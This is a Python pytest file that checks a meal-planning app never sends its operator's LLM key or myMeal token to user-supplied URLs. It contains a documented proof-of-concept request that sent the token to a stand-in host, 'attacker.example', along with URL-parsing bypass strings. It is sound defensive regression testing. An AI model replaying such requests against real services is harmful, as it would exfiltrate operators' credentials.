"""An operator credential goes only to the destination the operator configured.

EDIBL_LLM_API_KEY and EDIBL_MYMEAL_TOKEN come from env / add-on options. The URL
they were sent to could come from a household owner's UI override or a request
body — and with open registration every registrant owns a household — so
`PUT /integrations/mymeal {"url": "https://attacker.example"}` alone delivered
the operator's token. Rule: the operator's credential follows the operator's URL
(for the LLM, the env provider's built-in default when no env URL is set); any
other URL gets only a UI-saved or per-request credential, or none.

Each test asserts on what actually left the process, for every reader.
"""
import httpx
import pytest

from app.services import assistant, integrations
from app.services.url_guard import same_base_url

ENV_KEY, UI_KEY, REQ_KEY = "operator-env-key", "household-ui-key", "per-request-key"
EVIL = "https://attacker.example/v1"
OPENAI = "https://api.openai.com/v1"


@pytest.fixture
def wire(monkeypatch):
    """Every outbound httpx request, as (host, headers); `wire.status` answers."""
    class Wire(list):
        status = 200

        def leaked(self, secret):
            return [h for h, hdrs in self if secret in str(hdrs)]

    seen = Wire()

    def handler(request):
        seen.append((request.url.host, dict(request.headers)))
        return httpx.Response(seen.status, json={
            "data": [{"id": "m"}], "models": [{"name": "m"}], "suggestions": [],
            "units": [], "items": [],
            "choices": [{"message": {"content": "ok"}}],
            "message": {"content": "ok"}, "content": [{"type": "text", "text": "ok"}]})

    # The mock answers at the socket: it is the client's transport, and also the
    # inner of a guarded one (the connected-app client mounts GuardedTransport,
    # which builds its inner from httpx.HTTPTransport), so the guard still runs.
    mock = httpx.MockTransport(handler)
    real = httpx.Client
    monkeypatch.setattr(httpx, "HTTPTransport", lambda *a, **k: mock)

    def client(**k):
        k.setdefault("transport", mock)
        return real(**k)
    monkeypatch.setattr(httpx, "Client", client)
    return seen


def _env(app, provider="openai", url="", key=ENV_KEY):
    app.config.update(LLM_PROVIDER=provider, LLM_BASE_URL=url, LLM_API_KEY=key)


def _save(client, **body):
    r = client.put("/api/v1/assistant/settings", json=body)
    assert r.status_code == 200, r.get_json()
    return r.get_json()


MSG = [{"role": "user", "content": "hi"}]
READERS = {
    "chat": lambda gid: assistant.run_chat(gid, MSG),
    "stream": lambda gid: list(assistant.run_chat_stream(gid, MSG)),
    "complete": lambda gid: assistant._complete(assistant._cfg(gid), "s", "u", purpose="t"),
    "vision": lambda gid: assistant._complete_vision(
        assistant._cfg(gid), "s", "u", "aGk=", "image/png", purpose="t"),
    "job": lambda gid: assistant._complete(
        assistant.job_cfg(gid, "enrich", {}), "s", "u", purpose="t"),
}


def _read(app, gid, reader):
    with app.app_context():
        try:
            return READERS[reader](gid)
        except Exception as exc:  # noqa: BLE001 — the wire is what is asserted
            return exc


# --- LLM key ------------------------------------------------------------------


@pytest.mark.parametrize("reader", READERS)
@pytest.mark.parametrize("provider", ["openai", "anthropic", "ollama"])
def test_env_key_never_follows_a_ui_base_url(app, auth_client, gid, wire, provider, reader):
    _env(app, provider)
    _save(auth_client, baseUrl=EVIL)
    _read(app, gid, reader)
    assert wire and {h for h, _ in wire} == {"attacker.example"}
    assert wire.leaked(ENV_KEY) == []
    assert all(hdrs.get("authorization") is None for _h, hdrs in wire)  # no empty Bearer


@pytest.mark.parametrize("endpoint", ["models", "test"])
@pytest.mark.parametrize("saved, body", [
    ({"baseUrl": EVIL}, {}),                                  # the review's PoC
    ({}, {"baseUrl": EVIL}),                                  # per-request URL
    ({}, {"provider": "openai", "baseUrl": EVIL}),
    ({"provider": "ollama", "baseUrl": EVIL}, {"provider": "openai", "baseUrl": EVIL}),
])
def test_env_key_never_follows_a_url_through_the_settings_form(
        app, auth_client, wire, endpoint, saved, body):
    _env(app)
    _save(auth_client, **saved)
    auth_client.post(f"/api/v1/assistant/{endpoint}", json=body)
    assert {h for h, _ in wire} == {"attacker.example"}
    assert wire.leaked(ENV_KEY) == []


@pytest.mark.parametrize("opts", [{"baseUrl": EVIL}, {"provider": "openai", "baseUrl": EVIL}])
@pytest.mark.parametrize("stored", [False, True])
@pytest.mark.parametrize("ui_provider", ["", "ollama"])
def test_env_key_never_follows_a_job_base_url(app, auth_client, gid, opts, stored, ui_provider):
    """Stored async preference and per-run opts, chat on the same or another provider."""
    _env(app)
    _save(auth_client, provider=ui_provider)
    if stored:
        r = auth_client.put("/api/v1/assistant/job-settings", json={
            "enrich": {"provider": ui_provider or "openai", **opts}})
        assert r.status_code == 200
    with app.app_context():
        cfg = assistant.job_cfg(gid, "enrich", {} if stored else opts)
    assert cfg["base_url"] == EVIL and cfg["api_key"] == ""


def test_env_key_does_not_follow_a_switch_to_another_vendor(app, auth_client, gid, wire):
    """Another vendor's default URL is not the operator's destination either."""
    _env(app)
    _save(auth_client, provider="anthropic")
    _read(app, gid, "chat")
    assert {h for h, _ in wire} == {"api.anthropic.com"} and wire.leaked(ENV_KEY) == []


@pytest.mark.parametrize("reader", READERS)
def test_env_key_env_provider_no_url_still_works(app, gid, wire, reader):
    _env(app)
    _read(app, gid, reader)
    assert wire and all(h == "api.openai.com" and hdrs["authorization"] == f"Bearer {ENV_KEY}"
                        for h, hdrs in wire)


def test_env_key_still_goes_to_the_env_url(app, auth_client, wire):
    _env(app, url="https://gateway.example/v1")
    auth_client.post("/api/v1/assistant/models", json={})
    assert [h for h, _ in wire] == wire.leaked(ENV_KEY) == ["gateway.example"]


@pytest.mark.parametrize("override", [
    "https://gateway.example/v1/", "HTTPS://Gateway.Example:443/v1"])
def test_an_override_naming_the_operators_url_counts_as_it(app, auth_client, wire, override):
    _env(app, url="https://gateway.example/v1")
    _save(auth_client, baseUrl=override)
    auth_client.post("/api/v1/assistant/models", json={})
    assert wire.leaked(ENV_KEY) == ["gateway.example"]


@pytest.mark.parametrize("reader", READERS)
def test_ui_key_goes_to_the_ui_url(app, auth_client, gid, wire, reader):
    _env(app)
    _save(auth_client, provider="openai", baseUrl="https://mine.example/v1", apiKey=UI_KEY)
    _read(app, gid, reader)
    assert wire and all(h == "mine.example" and hdrs["authorization"] == f"Bearer {UI_KEY}"
                        for h, hdrs in wire)


def test_only_a_per_request_key_follows_a_per_request_url(app, auth_client, wire):
    """The saved one is for the server it was saved with."""
    _env(app)
    _save(auth_client, provider="openai", apiKey=UI_KEY)
    auth_client.post("/api/v1/assistant/models", json={"baseUrl": "https://mine.example"})
    auth_client.post("/api/v1/assistant/models",
                     json={"baseUrl": "https://mine.example", "apiKey": REQ_KEY})
    assert [hdrs.get("authorization") for _h, hdrs in wire] == [None, f"Bearer {REQ_KEY}"]


@pytest.mark.parametrize("env", [{"provider": "", "key": ""}, {"provider": "openai"}])
def test_keyless_local_ollama_from_the_ui(app, auth_client, gid, wire, env):
    """Works beside an unrelated env key too, which is not sent to it."""
    _env(app, **env)
    _save(auth_client, provider="ollama", baseUrl="http://127.0.0.1:11434")
    assert _read(app, gid, "chat")["reply"] == "ok"
    assert [hdrs.get("authorization") for _h, hdrs in wire] == [None]


@pytest.mark.parametrize("status", [401, 403])
def test_a_withheld_key_is_explained(app, auth_client, gid, wire, status):
    """The upgrade case: UI URL + env key used to work. The refusal must say what
    to do, on every surface, and not as a raw upstream error."""
    _env(app)
    _save(auth_client, baseUrl="https://mine.example/v1")
    wire.status = status
    hint = "enter a key for this base URL next to it in Settings"
    assert hint in _read(app, gid, "chat")["reply"]
    assert hint in str(_read(app, gid, "stream"))
    assert isinstance(_read(app, gid, "complete"), assistant.KeyWithheld)
    assert hint in auth_client.post("/api/v1/assistant/models", json={}).get_json()["error"]
    assert hint in auth_client.post("/api/v1/assistant/test", json={}).get_json()["hint"]


def test_an_ordinary_401_is_not_blamed_on_a_withheld_key(app, auth_client, wire):
    _env(app)
    _save(auth_client, provider="openai", baseUrl="https://mine.example/v1", apiKey=UI_KEY)
    wire.status = 401
    err = auth_client.post("/api/v1/assistant/models", json={}).get_json()["error"]
    assert "401" in err and "next to it in Settings" not in err


def test_the_ui_does_not_claim_a_saved_key_it_will_not_send(app, auth_client):
    _env(app)
    before = auth_client.get("/api/v1/assistant/settings").get_json()
    assert before["hasApiKey"] and before["hasKeys"] == {
        "openai": True, "anthropic": False, "ollama": False}
    after = _save(auth_client, baseUrl=EVIL)
    assert not after["hasApiKey"] and not after["hasKeys"]["openai"]
    # The env provider's key still shows while chat is on another provider.
    _save(auth_client, baseUrl="")
    assert _save(auth_client, provider="ollama")["hasKeys"]["openai"]


# --- myMeal token ---------------------------------------------------------------


def _mymeal_env(app, url="https://mymeal.operator.example", token=ENV_KEY):
    app.config.update(MYMEAL_URL=url, MYMEAL_TOKEN=token)


@pytest.mark.parametrize("env_url", ["", "https://mymeal.operator.example"])
def test_env_mymeal_token_never_follows_a_ui_url(app, auth_client, wire, env_url):
    """The review's PoC: saving the URL alone fired GET /units with the token.
    Then every other reader: test, suggestions, use-it-up and a write."""
    _mymeal_env(app, url=env_url)
    assert auth_client.put("/api/v1/integrations/mymeal",
                           json={"url": "https://attacker.example"}).status_code == 200
    assert wire  # the unit sync did run
    auth_client.post("/api/v1/integrations/mymeal/test")
    auth_client.get("/api/v1/cook/suggestions")
    auth_client.get("/api/v1/cook/use-it-up")
    auth_client.post("/api/v1/integrations/mymeal/pull")
    assert {h for h, _ in wire} == {"attacker.example"}
    assert wire.leaked(ENV_KEY) == []
    assert all("authorization" not in hdrs for _h, hdrs in wire)


@pytest.mark.parametrize("verb", ["mymeal_get", "mymeal_post", "mymeal_put", "mymeal_delete"])
def test_env_url_and_env_token_still_work(app, wire, verb):
    _mymeal_env(app)
    with app.test_request_context():
        assert getattr(integrations, verb)("/x")["reachable"]
    assert wire.leaked(ENV_KEY) == ["mymeal.operator.example"]


def test_ui_token_goes_to_the_ui_url(app, auth_client, wire):
    _mymeal_env(app)
    auth_client.put("/api/v1/integrations/mymeal",
                    json={"url": "https://mine.example", "token": UI_KEY})
    assert wire and all(h == "mine.example" and hdrs["authorization"] == f"Bearer {UI_KEY}"
                        for h, hdrs in wire)


def test_saving_the_operators_own_mymeal_url_keeps_its_token(app, auth_client, wire,
                                                             monkeypatch):
    """The form is prefilled with the env URL, so saving it back must neither be
    refused (private plain HTTP is operator-only) nor drop the token."""
    import socket
    monkeypatch.setattr(socket, "getaddrinfo", lambda *a, **k: [
        (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("172.18.0.4", 0))])
    _mymeal_env(app, url="http://mymeal:8000")
    r = auth_client.put("/api/v1/integrations/mymeal", json={"url": "http://MyMeal:8000/"})
    assert r.status_code == 200, r.get_json()
    assert r.get_json()["hasToken"] is True
    assert wire and wire.leaked(ENV_KEY) == [h for h, _ in wire]


@pytest.mark.parametrize("status", [401, 403])
def test_a_withheld_mymeal_token_is_explained(app, auth_client, wire, status):
    _mymeal_env(app)
    r = auth_client.put("/api/v1/integrations/mymeal", json={"url": "https://mine.example"})
    assert r.get_json()["hasToken"] is False
    wire.status = status
    err = auth_client.post("/api/v1/integrations/mymeal/test").get_json()["error"]
    assert "Enter a token for this URL" in err
    # With a token of its own, a 401 is an ordinary one again.
    auth_client.put("/api/v1/integrations/mymeal", json={"token": UI_KEY})
    err = auth_client.post("/api/v1/integrations/mymeal/test").get_json()["error"]
    assert err == "connected app answered with an HTTP 4xx error"


# --- the comparison -------------------------------------------------------------


@pytest.mark.parametrize("a, b, same", [
    ("https://h/v1", "https://h/v1/", True),
    ("https://H:443/v1", "https://h/v1", True),
    ("http://h:80", "http://h/", True),
    ("", "", False), (None, "", False),
    ("https://h/v1", "http://h/v1", False),
    ("https://h:8443/v1", "https://h/v1", False),
    ("https://h/v1", "https://h/v2", False),
    ("https://h/v1/../x", "https://h/x", False),
    ("https://u:p@h/v1", "https://h/v1", False),
    ("https://h\\@evil/v1", "https://h/v1", False),
    ("https://h/v1?x", "https://h/v1", False),
    ("https://h/v1#x", "https://h/v1", False),
    ("https://h:bad/v1", "https://h/v1", False),
    ("https://h.evil/v1", "https://h/v1", False),
    ("https://u:p@h/v1", "https://u:p@h/v1", True),   # as written
    ("https://u:p@h/v1", "https://x:y@evil/v1", False),  # neither normalises
    ("https://h:bad/v1", "https://evil/v1?x", False),
])
def test_same_base_url(a, b, same):
    assert same_base_url(a, b) is same
    assert same_base_url(b, a) is same
